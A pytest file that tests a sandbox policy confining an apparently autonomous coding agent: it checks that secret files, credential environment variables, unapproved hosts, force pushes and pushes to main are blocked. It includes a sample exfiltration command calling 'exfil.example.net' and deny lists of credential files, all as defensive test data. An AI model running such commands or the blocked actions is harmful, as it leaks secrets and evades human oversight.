"""Behavioral tests for scripts/ops/box_policy.py against the real repo box.toml."""
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "scripts" / "ops"))
import box_policy as bp  # noqa: E402


@pytest.fixture(scope="module")
def pol():
    return bp.load_policy(ROOT / "box.toml", ROOT)


def test_policy_loads_real_toml(pol):
    assert pol.max_wall_time_seconds == 3600 and pol.max_tool_calls == 120
    assert "api.github.com" in pol.allow_hosts and "WHOP_API_KEY" in pol.env_block
    assert pol.block_force_push and pol.block_main_push


@pytest.mark.parametrize("name", [".env", ".env.local", "apps/web/.env.production", "secrets/k.json",
                                  "x/aws-credentials.json", "id_rsa", "lumera-notes.md", "charcuterie-chick/a.md",
                                  "SignPreview/readme.md", "wolfprime/x.py", "vaultshield/y.ts"])
def test_read_denies_secrets_and_other_brands(pol, name):
    with pytest.raises(bp.BoxViolation):
        bp.check_read(pol, name)


def test_read_allows_normal_and_sibling_repo(pol):
    bp.check_read(pol, "scripts/ops/box_policy.py")
    bp.check_read(pol, ROOT.parent / "gse-ml-service" / "README.md")


def test_read_outside_allowlist_denied(pol):
    with pytest.raises(bp.BoxViolation):
        bp.check_read(pol, Path("C:/Users/Garrett/Documents/other.txt") if sys.platform == "win32" else "/etc/passwd")


def test_write_allowed_dirs_and_denied_targets(pol):
    bp.check_write(pol, "tests/ops/new_test.py")
    bp.check_write(pol, "docs/x.md")
    for bad in (".env", "apps/web/.env.local", "docs/PARTNER_POLICY.md", ".git/hooks/pre-commit", "package.json", "data/x.json"):
        with pytest.raises(bp.BoxViolation):
            bp.check_write(pol, bad)


@pytest.mark.parametrize("host", ["bedrock-runtime.us-east-1.amazonaws.com", "bedrock.us-west-2.amazonaws.com",
                                  "sportsbook.draftkings.com", "www.fanduel.com", "x.betmgm.com", "a.caesars.com"])
def test_denied_hosts(pol, host):
    with pytest.raises(bp.BoxViolation):
        bp.check_host(pol, host)


def test_allowlist_enforced(pol):
    bp.check_host(pol, "api.github.com")
    bp.check_host(pol, "openrouter.ai")
    with pytest.raises(bp.BoxViolation):
        bp.check_host(pol, "evil.example.com")


def test_urls_inside_argv_are_checked(pol):
    bp.check_argv(pol, ["curl", "https://api.github.com/user"])
    with pytest.raises(bp.BoxViolation):
        bp.check_argv(pol, ["curl", "-s", "https://bedrock-runtime.us-east-1.amazonaws.com/model/x/invoke"])
    with pytest.raises(bp.BoxViolation):
        bp.check_argv(pol, ["python", "-c", "import requests;requests.get('https://exfil.example.net/?k=1')"])


@pytest.mark.parametrize("argv", [["git", "push", "--force", "origin", "feat/x"], ["git", "push", "-f"],
                                  ["git", "push", "origin", "+feat/x"], ["git", "push", "origin", "main"],
                                  ["git", "push", "origin", "HEAD:main"]])
def test_dangerous_git_blocked(pol, argv):
    with pytest.raises(bp.BoxViolation):
        bp.check_argv(pol, argv)


def test_feature_branch_push_allowed(pol):
    bp.check_argv(pol, ["git", "push", "-u", "origin", "feat/gse-tier1-rollout-2026-12-01"])


def test_scrub_env_removes_secrets_and_bedrock(pol):
    env = {"PATH": "/bin", "AWS_ACCESS_KEY_ID": "a", "AWS_PROFILE": "p", "DATABASE_URL": "d", "NEON_DATABASE_URL": "n",
           "STRIPE_SECRET_KEY": "s", "WHOP_API_KEY": "w", "AWS_BEARER_TOKEN_BEDROCK": "b", "CLAUDE_CODE_USE_BEDROCK": "1",
           "TINKER_API_KEY": "t", "GSE_ENV": "dev"}
    out = bp.scrub_env(pol, env)
    for k in ("AWS_ACCESS_KEY_ID", "AWS_PROFILE", "DATABASE_URL", "NEON_DATABASE_URL", "STRIPE_SECRET_KEY", "WHOP_API_KEY",
              "AWS_BEARER_TOKEN_BEDROCK"):
        assert k not in out, k
    assert out["CLAUDE_CODE_USE_BEDROCK"] == "0" and out["GSE_BOX_ACTIVE"] == "1"
    assert out["TINKER_API_KEY"] == "t" and out["PATH"] == "/bin"


def test_run_boxed_end_to_end_scrubs_child_env(pol):
    cp = bp.run_boxed(pol, [sys.executable, "-c",
                            "import os;print(os.environ.get('WHOP_API_KEY','GONE'),os.environ['CLAUDE_CODE_USE_BEDROCK'])"],
                      environ={"WHOP_API_KEY": "secret", "CLAUDE_CODE_USE_BEDROCK": "1", "PATH": __import__('os').environ["PATH"],
                               "SYSTEMROOT": __import__('os').environ.get("SYSTEMROOT", "")})
    assert cp.returncode == 0 and cp.stdout.split() == ["GONE", "0"]


def test_run_boxed_refuses_before_launch(pol):
    with pytest.raises(bp.BoxViolation):
        bp.run_boxed(pol, ["git", "push", "--force"])


def test_supervisor_run_scrubs_env_and_blocks_violations(monkeypatch):
    import hermes_overnight_autonomous_supervisor as sup
    monkeypatch.setenv("WHOP_API_KEY", "leak")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "leak")
    code, tail = sup.run([sys.executable, "-c",
                          "import os;print(os.environ.get('WHOP_API_KEY','GONE'),os.environ.get('AWS_SECRET_ACCESS_KEY','GONE'))"])
    assert code == 0 and tail.split() == ["GONE", "GONE"]
    code, tail = sup.run(["git", "push", "origin", "main"])
    assert code == 77 and "BOX VIOLATION" in tail
